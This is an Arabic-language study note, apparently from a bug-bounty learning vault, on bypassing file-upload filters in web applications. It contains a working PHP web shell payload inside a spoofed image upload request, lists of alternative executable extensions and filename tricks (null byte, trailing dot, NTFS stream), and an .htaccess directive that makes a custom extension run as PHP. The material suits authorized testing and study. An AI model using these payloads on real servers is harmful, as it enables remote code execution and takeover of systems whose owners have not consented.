> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/03-file-upload-and-traversal/README|📁 03-file-upload-and-traversal]]

---

# 🗂️ تجاوز فلاتر الامتدادات ونوع المحتوى (File Upload Bypasses)

> **المرحلة**: 07.3 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $10,000

---

## ⚡ تكنيكات التجاوز في Burp Repeater

### 1. تلاعب نوع المحتوى (MIME-Type Spoofing):
ارفع ملف شل PHP ولكن غير الـ `Content-Type` إلى صورة:
```http
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
```

### 2. الامتدادات البديلة (Alternative Extensions):
إذا كان السيرفر يحظر `.php`:
- PHP: `.php3`, `.php4`, `.php5`, `.phtml`, `.phar`, `.pht`, `.pgif`
- ASP: `.aspx`, `.ashx`, `.asmx`, `.cer`
- JSP: `.jspx`, `.jsw`, `.jsv`, `.jspf`

### 3. تجاوز الفلاتر بالنقاط والمسافات والـ Null Byte:
- `shell.php.jpg`
- `shell.php%00.jpg` (Null Byte)
- `shell.php.` (Windows Trailing Dot)
- `shell.pHp` (حالة الأحرف)
- `shell.php::$DATA` (Windows NTFS Stream)

### 4. رفع ملف `.htaccess` مخصص:
إذا كان السيرفر لا يسمح برفع `.php` لكن يسمح بـ `.htaccess`:
```apache
AddType application/x-httpd-php .custom
```
ثم ارفع ملف `shell.custom` ليتم تنفيذه كـ PHP!
